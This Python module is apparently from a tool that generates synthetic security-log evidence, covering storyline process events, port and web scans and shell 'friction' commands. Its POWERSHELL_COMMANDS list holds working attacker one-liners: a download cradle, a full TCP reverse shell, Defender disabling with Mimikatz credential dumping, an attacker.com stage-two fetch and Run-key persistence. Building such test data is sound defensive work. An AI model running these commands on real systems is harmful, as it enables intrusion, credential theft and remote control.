# Copyright (c) 2026 Cisco Systems, Inc. and its affiliates
#
# Permission is hereby granted, free of charge, to any person obtaining a copy
# of this software and associated documentation files (the "Software"), to deal
# in the Software without restriction, including without limitation the rights
# to use, copy, modify, merge, publish, distribute, sublicense, and/or sell
# copies of the Software, and to permit persons to whom the Software is
# furnished to do so, subject to the following conditions:
#
# The above copyright notice and this permission notice shall be included in
# all copies or substantial portions of the Software.
#
# THE SOFTWARE IS PROVIDED "AS IS", WITHOUT WARRANTY OF ANY KIND, EXPRESS OR
# IMPLIED, INCLUDING BUT NOT LIMITED TO THE WARRANTIES OF MERCHANTABILITY,
# FITNESS FOR A PARTICULAR PURPOSE AND NONINFRINGEMENT. IN NO EVENT SHALL THE
# AUTHORS OR COPYRIGHT HOLDERS BE LIABLE FOR ANY CLAIM, DAMAGES OR OTHER
# LIABILITY, WHETHER IN AN ACTION OF CONTRACT, TORT OR OTHERWISE, ARISING FROM,
# OUT OF OR IN CONNECTION WITH THE SOFTWARE OR THE USE OR OTHER DEALINGS IN THE
# SOFTWARE.
#
# SPDX-License-Identifier: MIT

"""Storyline event scheduling and execution methods.

Contains the StorylineMixin with methods for:
- Storyline event execution (single and batch)
- Typed event dispatch (logon, process, connection, etc.)
- Supplementary event emission
- Command-line output file extraction
- Encoded PowerShell generation
"""

import base64
import binascii
import itertools
import logging
import math
import random
import re
import shlex
import string
from collections.abc import Iterable, Iterator, Sequence
from datetime import UTC, datetime, timedelta
from types import SimpleNamespace
from typing import Any

from pydantic import BaseModel, ConfigDict

from evidenceforge.events.content_identity import FileContentIdentity
from evidenceforge.events.lifecycle import SessionEndPlan
from evidenceforge.events.network import SignaturePredicate
from evidenceforge.generation.actions import (
    IdsAlertActionBundle,
    IdsAlertRequest,
    PortScanRequest,
    ScpReceiverFileActionBundle,
    ScpReceiverFileRequest,
    StagedArchiveSmbReadActionBundle,
    StagedArchiveSmbReadRequest,
    WebScanRequest,
)
from evidenceforge.generation.actions.rdp_session import (
    RDP_EXPLICIT_END_CLOSE_GAP_MAX_MILLISECONDS,
    rdp_action_deadline_source_tail,
    rdp_action_deadline_transport_headroom_seconds,
)
from evidenceforge.generation.activity.helpers import _get_os_category
from evidenceforge.generation.activity.http_content import (
    apply_transfer_size_variance,
    infer_mime_type_from_path,
    is_stable_resource_path,
    normalize_mime_type_for_path,
    response_size_for_mime,
    response_size_for_status,
)
from evidenceforge.generation.activity.network import _is_private_ip
from evidenceforge.generation.engine.storyline_helpers import http as http_helpers
from evidenceforge.generation.engine.storyline_helpers import ids as ids_helpers
from evidenceforge.generation.engine.storyline_helpers import periodic as periodic_helpers
from evidenceforge.generation.engine.storyline_helpers import process as process_helpers
from evidenceforge.generation.intent_ledger import IntentSection
from evidenceforge.generation.storage_world import CompiledStorageFile
from evidenceforge.generation.storyline_timing import StorylineTimingPlanner
from evidenceforge.generation.world_model import (
    RDP_BOOTSTRAP_MAX_LEAD_SECONDS,
    RDP_BOOTSTRAP_MIN_LEAD_SECONDS,
    RDP_SOURCE_PROCESS_MAX_LEAD_SECONDS,
    RDP_SOURCE_PROCESS_MIN_LEAD_SECONDS,
)
from evidenceforge.models.exceptions import StateError
from evidenceforge.models.scenario import (
    ConnectionEventSpec,
    EventSpacingConfig,
    SmbClientLocation,
    SmbShareLocation,
    StorylineEvent,
    System,
    User,
)
from evidenceforge.utils.rng import _get_rng, _stable_seed, stable_uuid
from evidenceforge.utils.time import ensure_utc, parse_duration, parse_iso8601

logger = logging.getLogger(__name__)

# Compatibility imports; execution calls the focused helper owners directly.
_c2_http_response_size = http_helpers._c2_http_response_size
_deround_storyline_transfer_size = http_helpers._deround_storyline_transfer_size
_is_c2_http_request = http_helpers._is_c2_http_request
_is_exfil_connection_spec = http_helpers._is_exfil_connection_spec
_is_round_transfer_size = http_helpers._is_round_transfer_size
_size_storyline_connection = http_helpers._size_storyline_connection
_storyline_http_response_body_len = http_helpers._storyline_http_response_body_len
_build_ids_alert_contexts = ids_helpers._build_ids_alert_contexts
_ids_attachment_ground_truth = ids_helpers._ids_attachment_ground_truth
_beacon_token_scope = periodic_helpers._beacon_token_scope
_choose_dns_tunnel_campaign_ttl = periodic_helpers._choose_dns_tunnel_campaign_ttl
_choose_dns_tunnel_response_template = periodic_helpers._choose_dns_tunnel_response_template
_choose_dns_tunnel_response_ttl = periodic_helpers._choose_dns_tunnel_response_ttl
_dns_periodic_exclusive_start_fence = periodic_helpers._dns_periodic_exclusive_start_fence
_dns_tunnel_background_txt_record = periodic_helpers._dns_tunnel_background_txt_record
_dns_tunnel_extra_labels = periodic_helpers._dns_tunnel_extra_labels
_entry_value = periodic_helpers._entry_value
_iter_dns_tunnel_ticks = periodic_helpers._iter_dns_tunnel_ticks
_iter_periodic_ticks = periodic_helpers._iter_periodic_ticks
_range_or_value = periodic_helpers._range_or_value
_render_beacon_template = periodic_helpers._render_beacon_template
_render_dns_tunnel_response_template = periodic_helpers._render_dns_tunnel_response_template
_weighted_profile_entry = periodic_helpers._weighted_profile_entry
_IPV4_LITERAL_RE = process_helpers._IPV4_LITERAL_RE
_MEDIUM_COMMANDS = process_helpers._MEDIUM_COMMANDS
_SHORT_COMMANDS = process_helpers._SHORT_COMMANDS
_estimate_process_lifetime = process_helpers._estimate_process_lifetime
_extract_sc_create_service_start_type = process_helpers._extract_sc_create_service_start_type
_extract_schtasks_option = process_helpers._extract_schtasks_option
_linux_shell_process_command_line = process_helpers._linux_shell_process_command_line
_normalize_storyline_process_image = process_helpers._normalize_storyline_process_image


_MAX_EMBEDDED_COMMAND_B64_CHARS = 16_384
_AUTHORED_EVENT_MAX_EARLY_JITTER_SECONDS = 30.0
_AUTHORED_RDP_FRONTIER_EPSILON = timedelta(microseconds=1)
_STORYLINE_SHELL_TEMPLATE_FORMATTER = string.Formatter()
_POWERSHELL_WEB_CMDLET_USER_AGENT = (
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) WindowsPowerShell/5.1"
)
_HTTP_USER_AGENT_OVERRIDE_PATTERNS = (
    re.compile(
        r"""(?ix)
        \B-useragent
        \s+
        (?P<quote>['"])
        (?P<value>[^'"]+)
        (?P=quote)
        """
    ),
    re.compile(
        r"""(?ix)
        user-agent
        ["'\]\s]*
        (?:,|=|=>)
        \s*
        (?P<quote>['"])
        (?P<value>[^'"]+)
        (?P=quote)
        """
    ),
)


_NET_USER_ADD_WITH_PASSWORD_RE = re.compile(
    r"\bnet1?\s+user\s+(?P<username>\S+)\s+(?P<password>\S+)\s+/add\b",
    re.IGNORECASE,
)
_LINUX_STORYLINE_FRICTION_MARKERS = (
    "mysqldump",
    "gzip ",
    "tar ",
    "zip ",
    "scp ",
    "sftp ",
    "rsync ",
)


def _linux_storyline_tokens(command_line: str) -> list[str]:
    """Return shell-like tokens for simple Linux storyline command inspection."""
    try:
        return shlex.split(command_line)
    except ValueError:
        return command_line.split()


def _linux_local_path_args(command_line: str) -> list[str]:
    """Extract local-looking path arguments from a Linux shell command."""
    paths: list[str] = []
    skip_next = False
    for token in _linux_storyline_tokens(command_line)[1:]:
        token = token.strip().rstrip(";,")
        if not token:
            continue
        if skip_next:
            skip_next = False
            continue
        if token in {">", ">>", "1>", "2>", "&>"}:
            skip_next = True
            continue
        if token.startswith((">", "1>", "2>", "&>")):
            token = token.lstrip("012&>")
        if not token or token.startswith("-"):
            continue
        if "@" in token.split(":", 1)[0] and ":" in token:
            continue
        if token.startswith(("/", "~/", "./", "../")) or re.search(
            r"\.(?:sql|gz|tgz|tar|zip|7z|csv|json|db|sqlite)(?:$|[.])",
            token,
            re.IGNORECASE,
        ):
            paths.append(token)
    return paths


def _linux_path_directory(path: str | None) -> str:
    """Return a shell-safe parent directory for Linux path probes."""
    if not path:
        return "/tmp"
    unquoted = path.strip("\"'")
    if "/" not in unquoted:
        return "."
    directory = unquoted.rsplit("/", 1)[0] or "/"
    return shlex.quote(directory)


def _linux_mysqldump_database(command_line: str) -> str:
    """Extract a conservative database token from a mysqldump command line."""
    tokens = _linux_storyline_tokens(command_line)
    for token in tokens[1:]:
        if token in {">", ">>", "1>", "2>", "&>"}:
            break
        if token.startswith("-"):
            continue
        candidate = token.strip("\"'")
        if re.fullmatch(r"[A-Za-z0-9_]+", candidate):
            return candidate
    return "mysql"


def _storyline_shell_friction_pool(name: str) -> list[str]:
    """Load a storyline shell-friction template pool from bash_commands.yaml."""
    from evidenceforge.generation.activity.bash_commands import load_bash_commands

    raw = load_bash_commands().get("storyline_friction", {}).get(name, [])
    if not isinstance(raw, list):
        return []
    return [item for item in raw if isinstance(item, str) and item.strip()]


def _render_storyline_shell_friction_template(
    template: str,
    values: dict[str, str],
) -> str | None:
    """Render one shell-friction template if all placeholders are known and safe.

    Shell-friction templates can come from project-local configuration overlays, so
    keep this renderer to a small literal-plus-placeholder language. Rejecting
    Python format conversions/specifiers prevents malformed or hostile overlay
    entries from crashing generation or requesting excessive output widths.
    """
    try:
        parsed = list(_STORYLINE_SHELL_TEMPLATE_FORMATTER.parse(template))
    except ValueError:
        return None

    rendered: list[str] = []
    for literal_text, field_name, format_spec, conversion in parsed:
        rendered.append(literal_text)
        if field_name is None:
            continue
        if field_name not in values or conversion is not None or format_spec:
            return None
        rendered.append(values[field_name])

    rendered_text = "".join(rendered)
    if re.search(r"{[^{}]+}", rendered_text):
        return None
    rendered_text = re.sub(r"\s+", " ", rendered_text).strip()
    return rendered_text or None


def _linux_storyline_shell_friction_commands(
    *,
    username: str,
    process_name: str,
    command_line: str,
    output_file: str | None,
    rng: random.Random,
) -> list[str]:
    """Return small operator-prep commands around high-risk Linux storyline commands."""
    command_l = command_line.lower()
    process_base = process_name.rsplit("/", 1)[-1].lower()
    if username != "root" and not any(
        marker in command_l for marker in _LINUX_STORYLINE_FRICTION_MARKERS
    ):
        return []

    local_paths = _linux_local_path_args(command_line)
    primary_path = local_paths[0] if local_paths else output_file
    path_value = shlex.quote(primary_path) if primary_path else ""
    output_path_value = shlex.quote(output_file) if output_file else path_value
    directory_value = _linux_path_directory(output_file or primary_path)
    values = {
        "database": _linux_mysqldump_database(command_line),
        "directory": directory_value,
        "path": path_value or output_path_value,
        "output_path": output_path_value,
    }

    templates: list[str] = []
    if "mysqldump" in command_l or process_base == "mysqldump":
        common = _storyline_shell_friction_pool("common_probe")
        if common:
            templates.append(rng.choice(common))
        templates.extend(_storyline_shell_friction_pool("before_database_dump"))
    elif process_base in {"gzip", "tar", "zip", "7z"} or any(
        marker in command_l for marker in ("gzip ", "tar ", "zip ")
    ):
        pool = _storyline_shell_friction_pool("before_archive_transform")
        templates.extend(rng.sample(pool, k=min(2, len(pool))))
    elif process_base in {"scp", "sftp", "rsync"} or any(
        marker in command_l for marker in ("scp ", "sftp ", "rsync ")
    ):
        pool = _storyline_shell_friction_pool("before_file_transfer")
        templates.extend(rng.sample(pool, k=min(2, len(pool))))

    commands: list[str] = []
    seen: set[str] = set()
    for template in templates:
        command = _render_storyline_shell_friction_template(template, values)
        if command is None or command in seen:
            continue
        seen.add(command)
        commands.append(command)
    return commands


def _process_owns_storyline_multipart_upload(
    process: Any,
    image: str,
    spec: Any,
) -> bool:
    """Return whether one live curl process owns an authored multipart upload."""

    multipart = getattr(spec, "request_multipart", None)
    if multipart is None:
        return False
    if image.rsplit("\\", 1)[-1].rsplit("/", 1)[-1].casefold() not in {"curl", "curl.exe"}:
        return False
    command = str(getattr(process, "command_line", "") or "")
    command_lower = command.casefold()
    if not any(marker in command_lower for marker in (" -f ", " --form ")):
        return False
    target = f"{getattr(spec, 'hostname', '') or getattr(spec, 'dst_ip', '')}"
    target += str(getattr(spec, "uri", "") or "/")
    if target.casefold() not in command_lower:
        return False

    local_paths: list[str] = []

    def collect(parts: Any) -> None:
        for part in parts or ():
            local_path = str(getattr(part, "local_source_path", "") or "")
            if local_path:
                local_paths.append(local_path)
            collect(getattr(part, "parts", ()))

    collect(getattr(multipart, "parts", ()))
    return bool(local_paths) and all(path.casefold() in command_lower for path in local_paths)


def _storyline_event_offsets(
    num_events: int,
    rng: random.Random,
    spacing: EventSpacingConfig | None,
) -> list[float]:
    """Return child-event offsets for one storyline/red-herring step."""
    from evidenceforge.utils.timing import typing_cadence

    if not isinstance(spacing, EventSpacingConfig) or spacing.mode == "human":
        return typing_cadence(num_events, rng)
    if num_events <= 0:
        return []
    if spacing.mode == "automated":
        min_delay = parse_duration(spacing.min_delay or "50ms").total_seconds()
        max_delay = parse_duration(spacing.max_delay or "2s").total_seconds()
        offsets = [0.0]
        elapsed = 0.0
        for _ in range(1, num_events):
            elapsed += rng.uniform(min_delay, max_delay)
            offsets.append(elapsed)
        return offsets
    if spacing.mode == "interval":
        interval = parse_duration(spacing.interval or "1s").total_seconds()
        offsets = []
        last_offset = 0.0
        for index in range(num_events):
            nominal = interval * index
            jitter_offset = (
                rng.uniform(-spacing.jitter * interval, spacing.jitter * interval)
                if index > 0 and spacing.jitter > 0.0
                else 0.0
            )
            offset = max(0.0, nominal + jitter_offset)
            if index > 0 and offset <= last_offset:
                offset = last_offset + 0.001
            offsets.append(offset)
            last_offset = offset
        return offsets
    if len(spacing.offsets) != num_events:
        raise ValueError(
            "event_spacing explicit_offsets must provide exactly one offset per child event"
        )
    offsets = [parse_duration(offset).total_seconds() for offset in spacing.offsets]
    if offsets != sorted(offsets):
        raise ValueError("event_spacing explicit_offsets must be monotonic")
    return offsets


def _storyline_session_required_until(
    event_time: datetime,
    cadence_offsets: Sequence[float],
    event_index: int,
    future_specs: Sequence[Any] = (),
) -> datetime | None:
    """Return the derived lifecycle horizon for an authored remote session."""

    if not cadence_offsets or event_index >= len(cadence_offsets) - 1:
        return None
    remaining_seconds = max(0.0, cadence_offsets[-1] - cadence_offsets[event_index])
    process_tail_seconds = 0.0
    for future_spec in future_specs:
        if getattr(future_spec, "type", "") != "process":
            continue
        process_name = str(getattr(future_spec, "process_name", "") or "")
        command_line = str(getattr(future_spec, "command_line", "") or process_name)
        lifetime = process_helpers._estimate_process_lifetime(process_name, command_line)
        if lifetime is not None:
            # Same-shell child execution is serialized. Its maximum modeled
            # lifetime contributes to when later authored children may start.
            process_tail_seconds += lifetime[1] + 2.0
    return event_time + timedelta(seconds=remaining_seconds + process_tail_seconds)


def _effective_rate_interval(rate: float, count: int | None, rng) -> float:
    """Return interval for rate-based bulk events.

    Explicit count-based events stay exact. Duration/end-time based events treat
    rate as an average throughput and apply deterministic per-campaign drift so
    repeated scans with the same nominal rate do not produce identical counts.
    """
    if not math.isfinite(rate) or rate <= 0.0:
        raise ValueError(f"rate must be a positive finite number, got {rate!r}")
    effective_rate = rate
    if count is None:
        effective_rate *= rng.uniform(0.82, 1.18)
    return 1.0 / effective_rate


def _web_scan_connection_profile(rng, *, is_tls: bool = False) -> tuple[str, float, int, int]:
    """Return source-native connection outcome fields for one web-scan attempt."""
    conn_state = rng.choices(
        ["SF", "S0", "RSTO", "RSTR"],
        weights=[88, 4, 5, 3],
        k=1,
    )[0]
    if conn_state == "S0":
        return conn_state, rng.uniform(0.002, 0.08), rng.randint(44, 220), 0
    if conn_state in {"RSTO", "RSTR"}:
        return conn_state, rng.uniform(0.01, 0.3), rng.randint(80, 900), rng.randint(0, 400)
    if is_tls:
        if rng.random() < 0.72:
            duration = rng.uniform(0.8, 3.5)
        elif rng.random() < 0.92:
            duration = min(rng.lognormvariate(1.0, 0.75), 12.0)
        else:
            duration = rng.uniform(6.0, 18.0)
        return conn_state, duration, rng.randint(260, 2600), rng.randint(700, 12000)
    return conn_state, rng.uniform(0.01, 0.5), rng.randint(200, 2000), rng.randint(200, 5000)


_SCAN_PORT_SERVICES = {
    22: "ssh",
    53: "dns",
    80: "http",
    443: "ssl",
    445: "smb",
    3306: "mysql",
    3389: "rdp",
    5432: "postgresql",
    8080: "http",
}
_SCAN_SERVICE_ALIASES = {
    22: {"ssh", "sshd", "openssh"},
    53: {"dns", "bind", "named", "ad-ds"},
    80: {"http", "apache", "apache2", "nginx", "httpd", "iis", "gunicorn"},
    443: {"https", "ssl", "tls", "apache", "apache2", "nginx", "httpd", "iis"},
    445: {"smb", "samba", "lanmanserver", "ad-ds"},
    3306: {"mysql", "mariadb"},
    3389: {"rdp", "termservice", "terminal-services"},
    5432: {"postgres", "postgresql"},
    8080: {"http", "apache", "apache2", "nginx", "httpd", "gunicorn", "tomcat", "squid"},
}


def _inventory_token(value: str) -> str:
    """Normalize scenario inventory labels for lightweight matching."""
    return value.lower().replace(" ", "-").replace("_", "-")


def _scan_target_exposes_port(
    target_system: System | None,
    port: int,
    *,
    external: bool = False,
) -> bool:
    """Return whether target inventory suggests a scan should find an open port."""
    if target_system is None:
        return False
    if external and port not in {80, 443, 8080}:
        return False
    services = {_inventory_token(service) for service in target_system.services}
    roles = {_inventory_token(role) for role in target_system.roles}
    system_type = _inventory_token(target_system.type)
    if services & _SCAN_SERVICE_ALIASES.get(port, set()):
        return True
    if port in {80, 443, 8080} and roles & {"web-server", "app-server", "forward-proxy"}:
        return True
    if port == 445 and (system_type == "domain-controller" or "file-server" in roles):
        return True
    if port == 3306 and "database" in roles:
        return True
    if port == 53 and "dns-server" in roles:
        return True
    if port == 3389 and "windows" in target_system.os.lower() and not external:
        return True
    return False


def _iter_shuffled_port_scan_pairs(
    targets: Sequence[str],
    ports: Sequence[int],
    rng: random.Random,
) -> Iterator[tuple[str, int]]:
    """Yield each target/port probe once in deterministic pseudo-shuffled order.

    Port-scan scenarios can legitimately describe thousands of targets and
    thousands of ports. Building and shuffling the full Cartesian product would
    allocate one tuple per probe up front, so this uses an affine permutation of
    the flattened index space instead. Memory stays proportional to the already
    resolved target and port lists while preserving a randomized probe order.
    """
    target_count = len(targets)
    port_count = len(ports)
    total_pairs = target_count * port_count
    if total_pairs == 0:
        return

    offset = rng.randrange(total_pairs)
    step = 1
    if total_pairs > 1:
        step = rng.randrange(1, total_pairs)
        if math.gcd(step, total_pairs) != 1:
            for delta in range(1, 1025):
                candidate = (step + delta) % total_pairs or 1
                if math.gcd(candidate, total_pairs) == 1:
                    step = candidate
                    break
            else:
                step = 1

    for sequence_index in range(total_pairs):
        probe_index = (offset + sequence_index * step) % total_pairs
        target_index, port_index = divmod(probe_index, port_count)
        yield targets[target_index], ports[port_index]


def _sample_network_hosts(
    network: Any,
    count: int,
    rng: random.Random,
) -> list[str]:
    """Sample host addresses in O(requested targets) for IPv4 or enormous IPv6 networks."""

    import ipaddress
    import sys

    if network.version == 4:
        edge_reserve = 2 if network.prefixlen < 31 else 0
        first_address = int(network.network_address) + (1 if edge_reserve else 0)
    else:
        edge_reserve = 1 if network.prefixlen < 127 else 0
        first_address = int(network.network_address) + edge_reserve
    population_size = max(0, int(network.num_addresses) - edge_reserve)
    sample_size = min(max(0, count), population_size)
    if population_size <= sys.maxsize:
        offsets = rng.sample(range(population_size), sample_size)
    else:
        offsets = []
        seen_offsets: set[int] = set()
        while len(offsets) < sample_size:
            offset = rng.randrange(population_size)
            if offset not in seen_offsets:
                seen_offsets.add(offset)
                offsets.append(offset)
    return [str(ipaddress.ip_address(first_address + offset)) for offset in offsets]


class ScanTransportOutcome(BaseModel):
    """A target transport result, independent of any enforcing policy."""

    model_config = ConfigDict(frozen=True, extra="forbid")
    conn_state: str
    service: str
    duration: float
    orig_bytes: int
    resp_bytes: int


def _port_scan_connection_profile(
    rng,
    *,
    port: int,
    target_system: System | None,
    external: bool,
    default_deny_state: str,
) -> ScanTransportOutcome:
    """Return target response/no-response facts without claiming enforcement."""
    if _scan_target_exposes_port(target_system, port, external=external) and rng.random() > 0.14:
        conn_state = rng.choices(["SF", "RSTO", "RSTR"], weights=[78, 12, 10], k=1)[0]
        service = _SCAN_PORT_SERVICES.get(port, "")
        if conn_state == "SF":
            return ScanTransportOutcome(
                conn_state=conn_state,
                service=service,
                duration=rng.uniform(0.04, 0.95),
                orig_bytes=rng.randint(0, 160),
                resp_bytes=rng.randint(0, 900),
            )
        return ScanTransportOutcome(
            conn_state=conn_state,
            service=service,
            duration=rng.uniform(0.01, 0.35),
            orig_bytes=rng.randint(0, 120),
            resp_bytes=rng.randint(0, 240),
        )

    if default_deny_state == "REJ":
        conn_state = rng.choices(["REJ", "S0"], weights=[72, 28], k=1)[0]
    else:
        conn_state = rng.choices(["S0", "REJ"], weights=[72, 28], k=1)[0]
    if conn_state == "S0":
        return ScanTransportOutcome(
            conn_state=conn_state,
            service="",
            duration=rng.uniform(1.2, 7.0),
            orig_bytes=rng.randint(0, 64),
            resp_bytes=0,
        )
    return ScanTransportOutcome(
        conn_state=conn_state,
        service="",
        duration=rng.uniform(0.003, 0.2),
        orig_bytes=rng.randint(0, 96),
        resp_bytes=rng.randint(0, 80),
    )


def _observed_web_scan_status(path_entry: dict[str, Any], rng) -> int:
    """Return one request's observed HTTP status with sparse scan-time drift."""
    status = int(path_entry.get("status", 404))
    if rng.random() >= 0.08:
        return status
    if status == 200:
        return rng.choices([301, 302, 403, 404, 500], weights=[24, 16, 18, 34, 8], k=1)[0]
    if status in {301, 302}:
        return rng.choice([200, 403, 404])
    if status == 403:
        return rng.choices([401, 404, 429, 500], weights=[18, 58, 18, 6], k=1)[0]
    if status == 404:
        return rng.choices([403, 429, 500], weights=[72, 20, 8], k=1)[0]
    return status


def _web_scan_uri_with_runtime_variation(uri: str, request_count: int, rng) -> str:
    """Return scanner URI with sparse per-request query noise."""
    if "?" in uri or rng.random() >= 0.24:
        return uri
    separator = "&" if "?" in uri else "?"
    if rng.random() < 0.34:
        param = rng.choice(("v", "_", "cache", "rnd"))
        value = rng.randbytes(rng.randint(2, 5)).hex()
    elif rng.random() < 0.68:
        param = rng.choice(("id", "page", "item", "debug"))
        value = str((request_count * rng.randint(3, 17) + rng.randint(1, 2009)) % 10000)
    else:
        param = rng.choice(("return", "next", "url"))
        value = rng.choice(("%2F", "%2Flogin", "%2Fadmin", "%2Findex.php"))
    return f"{uri}{separator}{param}={value}"


def _web_scan_path_allows_referrer(path_entry: dict[str, Any]) -> bool:
    """Return whether a scanner path plausibly carries a crawl Referer."""
    uri = str(path_entry.get("uri", ""))
    status = int(path_entry.get("status", 404))
    if path_entry.get("ids") or status >= 400:
        return False
    suspicious_prefixes = (
        "/.",
        "/admin",
        "/wp-",
        "/phpmyadmin",
        "/server-status",
        "/cgi-bin",
    )
    return not uri.lower().startswith(suspicious_prefixes)


# Realistic decoded PowerShell commands for base64 encoding
POWERSHELL_COMMANDS = [
    "IEX (New-Object Net.WebClient).DownloadString('http://192.168.1.100/payload.ps1')",
    "$s=New-Object IO.MemoryStream(,[Convert]::FromBase64String('H4sIAAAA'));IEX (New-Object IO.StreamReader(New-Object IO.Compression.GzipStream($s,[IO.Compression.CompressionMode]::Decompress))).ReadToEnd()",
    "Invoke-Expression (Invoke-WebRequest -Uri 'http://10.10.14.5:8080/shell.ps1' -UseBasicParsing).Content",
    "$c=New-Object Net.Sockets.TCPClient('10.10.14.5',4444);$s=$c.GetStream();[byte[]]$b=0..65535|%{0};while(($i=$s.Read($b,0,$b.Length)) -ne 0){$d=(New-Object Text.ASCIIEncoding).GetString($b,0,$i);$r=(iex $d 2>&1|Out-String);$r2=$r+'PS '+(pwd).Path+'> ';$sb=([text.encoding]::ASCII).GetBytes($r2);$s.Write($sb,0,$sb.Length);$s.Flush()};$c.Close()",
    "Set-MpPreference -DisableRealtimeMonitoring $true; Import-Module C:\\Users\\Public\\mimikatz.ps1; Invoke-Mimikatz -DumpCreds",
    "[System.Reflection.Assembly]::LoadWithPartialName('Microsoft.VisualBasic');$c=[Microsoft.VisualBasic.Interaction]::CallByName([type]'SEBr'+'owse','Nav' + 'igate',[Microsoft.VisualBasic.CallType]::Method,@('http://attacker.com/stage2'))",
    "Add-Type -AssemblyName System.IO.Compression.FileSystem;[System.IO.Compression.ZipFile]::ExtractToDirectory('C:\\Users\\Public\\data.zip','C:\\Users\\Public\\exfil')",
    "Get-ChildItem -Path C:\\Users -Recurse -Include *.docx,*.xlsx,*.pdf | Copy-Item -Destination C:\\Users\\Public\\staging",
    "Invoke-Command -ComputerName DC-01 -ScriptBlock { Get-ADUser -Filter * -Properties * | Export-Csv C:\\temp\\users.csv }",
    "New-ItemProperty -Path 'HKLM:\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run' -Name 'WindowsUpdate' -Value 'powershell.exe -w hidden -ep bypass -f C:\\Users\\Public\\update.ps1'",
]


_SHORT_O_OUTPUT_TOOLS: frozenset[str] = frozenset(
    {"curl", "wget", "nmap", "tar", "zip", "7z", "7za", "mysql", "mysqldump", "psql", "sqlcmd"}
)
_COPY_COMMANDS: frozenset[str] = frozenset({"cp", "mv", "copy", "move", "xcopy"})
_SHELL_OPERATORS: frozenset[str] = frozenset({"&&", "||", ";", "|", "&"})


def _command_token_name(token: str) -> str:
    """Return a command token's lowercase basename without a Windows ``.exe`` suffix."""
    name = token.replace("\\", "/").rsplit("/", 1)[-1].lower()
    return name.removesuffix(".exe")


def _copy_destination(parts: list[str], os_category: str) -> str | None:
    """Return the destination a copy or move command writes, when it names one."""
    for index, token in enumerate(parts):
        if _command_token_name(token) not in _COPY_COMMANDS:
            continue
        operands: list[str] = []
        for operand in parts[index + 1 :]:
            if operand in _SHELL_OPERATORS:
                break
            if operand.startswith("-") or (os_category == "windows" and operand.startswith("/")):
                continue
            operands.append(operand.strip("\"'"))
        if len(operands) < 2:
            return None
        destination = operands[-1]
        separator = "\\" if os_category == "windows" else "/"
        if destination.endswith(("/", "\\")):
            source_name = operands[0].replace("\\", "/").rsplit("/", 1)[-1]
            return f"{destination}{source_name}" if source_name else None
        if separator not in destination.replace("/", separator):
            return None
        return destination
    return None


class StorylineMixin:
    """Mixin providing storyline event scheduling and execution methods."""

    def _resolve_scenario_network_host(self, host: str, *, src_host: str = "") -> str | None:
        """Resolve a scenario-authored host through network identities first."""

        if not host or process_helpers._IPV4_LITERAL_RE.fullmatch(host):
            return host if process_helpers._IPV4_LITERAL_RE.fullmatch(host or "") else None
        resolver = getattr(self, "network_resolver", None)
        if resolver is not None:
            resolved = resolver.resolve_host(host, src_host=src_host)
            return resolved.ip
        from evidenceforge.generation.activity.dns_registry import resolve_domain_ip

        return resolve_domain_ip(host, src_host=src_host)

    def _ensure_account_sid_tracking(self) -> None:
        """Initialize the account SID tracking dict if not already present."""
        if not hasattr(self, "_created_account_sids"):
            self._created_account_sids: dict[str, str] = {}
        if not hasattr(self, "_created_account_effect_times"):
            self._created_account_effect_times: dict[tuple[str, str], datetime] = {}
        if not hasattr(self, "_storyline_host_available_at"):
            self._storyline_host_available_at: dict[tuple[str, str], datetime] = {}

    def _record_last_storyline_process(
        self, system: System, pid: int, image: str, command_line: str = ""
    ) -> None:
        """Record the last storyline process by host for later network provenance."""
        if not hasattr(self, "_last_storyline_process_by_system"):
            self._last_storyline_process_by_system: dict[str, tuple[int, str]] = {}
        self._last_storyline_process_by_system[system.hostname] = (pid, image)
        self._last_storyline_pid = pid
        self._last_storyline_image = image
        self._last_storyline_system = system.hostname
        if command_line:
            if not hasattr(self, "_last_storyline_process_command_by_system"):
                self._last_storyline_process_command_by_system: dict[str, tuple[int, str, str]] = {}
            self._last_storyline_process_command_by_system[system.hostname] = (
                pid,
                image,
                command_line,
            )

    def _record_storyline_process_ref(
        self,
        *,
        actor: User,
        system: System,
        process_ref: str,
        pid: int,
        image: str,
    ) -> None:
        """Record an explicit storyline process reference for later parentage."""
        if not hasattr(self, "_storyline_process_refs"):
            self._storyline_process_refs: dict[
                tuple[str, str, str], tuple[int, str] | tuple[int, str, str]
            ] = {}
        state = getattr(self, "state_manager", None)
        if state is None:
            state = getattr(getattr(self, "activity_generator", None), "state_manager", None)
        resolver = getattr(state, "get_process_identity", None)
        identity = resolver(system.hostname, pid) if callable(resolver) else None
        self._storyline_process_refs[(system.hostname, actor.username, process_ref)] = (
            (pid, image, identity.object_id) if identity is not None else (pid, image)
        )

    def _storyline_process_ref_for_parent(
        self,
        *,
        actor: User,
        system: System,
        parent_ref: str | None,
    ) -> tuple[int, str] | None:
        """Resolve an explicit parent_ref to a known storyline process."""
        if parent_ref is None:
            return None
        refs = getattr(self, "_storyline_process_refs", {})
        key = (system.hostname, actor.username, parent_ref)
        resolved = refs.get(key)
        if resolved is None:
            return None
        pid, image = resolved[:2]
        state_manager = getattr(self, "state_manager", None)
        if state_manager is None:
            activity_generator = getattr(self, "activity_generator", None)
            state_manager = getattr(activity_generator, "state_manager", None)
        if state_manager is None:
            return resolved[:2]
        process = state_manager.get_process(system.hostname, pid)
        if (
            process is None
            or process.image != image
            or (len(resolved) == 3 and process.ecar_object_id != resolved[2])
        ):
            refs.pop(key, None)
            return None
        return resolved[:2]

    def _storyline_process_ref_release_index(
        self,
        *,
        actor: User,
        system: System,
        process_ref: str,
    ) -> int:
        """Return the last storyline group that requires one named process to be live."""

        target_key = (system.hostname.casefold(), actor.username.casefold(), process_ref)
        active_ref_by_actor_system: dict[tuple[str, str], str] = {}
        release_indices: dict[tuple[str, str, str], int] = {}
        for event_index, storyline_event in enumerate(self.scenario.storyline):
            actor_system = (
                storyline_event.system.casefold(),
                storyline_event.actor.casefold(),
            )
            for candidate in storyline_event.events:
                candidate_type = getattr(candidate, "type", "")
                if candidate_type == "process":
                    parent_ref = getattr(candidate, "parent_ref", None)
                    if parent_ref is not None:
                        parent_key = (*actor_system, parent_ref)
                        release_indices[parent_key] = max(
                            event_index,
                            release_indices.get(parent_key, event_index),
                        )
                    candidate_ref = getattr(candidate, "process_ref", None)
                    if candidate_ref is not None:
                        active_ref_by_actor_system[actor_system] = candidate_ref
                        release_indices.setdefault((*actor_system, candidate_ref), event_index)
                elif candidate_type == "macos_launch_item":
                    caller_key = (*actor_system, candidate.caller_ref)
